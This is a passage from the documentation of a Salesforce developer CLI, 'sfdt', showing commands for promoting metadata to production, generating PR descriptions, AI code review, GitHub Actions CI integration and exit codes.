sfdt compare --source staging --target production --output deploy/promote.xml
sf project deploy start --manifest deploy/promote.xml --target-org production
```

### Generate a PR description before opening a PR

```bash
sfdt pr-description --output pr-body.md
# paste pr-body.md content into the GitHub PR description
# or write directly to gh:
sfdt pr-description | gh pr create --title "feat: ..." --body-file /dev/stdin
```

### Review code before merging

```bash
sfdt review --base main
# or from the PR:
sfdt review --base origin/main
# in CI: post the review on the PR and fail the job on a HIGH or CRITICAL finding
sfdt review --base origin/main --comment --fail-on high
```

---

## CI/CD integration

sfdt commands are non-interactive when stdin is not a TTY — confirmations are skipped and the command exits with an appropriate exit code.

### GitHub Actions example

```yaml
- name: Preflight and deploy
  run: |
    sfdt preflight
    sfdt test
    sfdt deploy --skip-preflight
  env:
    SFDX_AUTH_URL: ${{ secrets.SFDX_AUTH_URL }}
```

### Using the AI commands in CI

For Gemini or OpenAI in CI, install and authenticate the matching CLI before running sfdt:

```yaml
- name: Explain failure
  if: failure()
  run: sfdt explain --latest
```

Claude is not suitable for CI use (it requires an interactive session). Use Gemini or OpenAI for CI-based AI commands.

### Exit codes

All sfdt commands exit `0` on success and `1` on failure. Use standard shell `set -e` or check `$?` to gate subsequent steps.
